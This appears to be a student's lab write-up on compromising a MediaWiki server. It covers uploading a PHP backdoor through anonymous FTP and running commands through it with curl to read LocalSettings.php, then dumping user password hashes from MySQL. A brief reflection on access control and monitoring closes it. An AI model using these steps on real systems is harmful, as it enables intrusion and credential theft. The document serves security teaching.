### FTP
* Logging into FTP 
* `ftp anonymous@10.0.5.25`
* `cd upload` (to change directory to the upload directory)
* `ldc ~/webshell/` (to change local directory)
* `put testfile.txt` (to upload testfile)
* `ls` (to check the directory and see if your file uploaded)

#### Using Curl
* To find more information using the webshell, we can use curl in the terminal
* `curl http://10.0.5.25/upload/andy-backdoor.php?cmd=ls+/var/www/html`
* `curl http://10.0.5.25/upload/andy-backdoor.php?cmd=cat+/var/www/html/LocalSettings.php`

#### MySQL
* `/bin/mysql -u root -p`
* `use mediawiki`
* `SELECT user_name, user_password FROM user;`

## Reflection
* As an administrator they should be sure that their services are configured well, which means allowing only those who should have access, have access, and those who are unidentified, don't have access. If they manage to get in, those unidentified users should not be able to change anything within the server. There should be good moderation on the servers, to check for any suspicious or unusual activity. 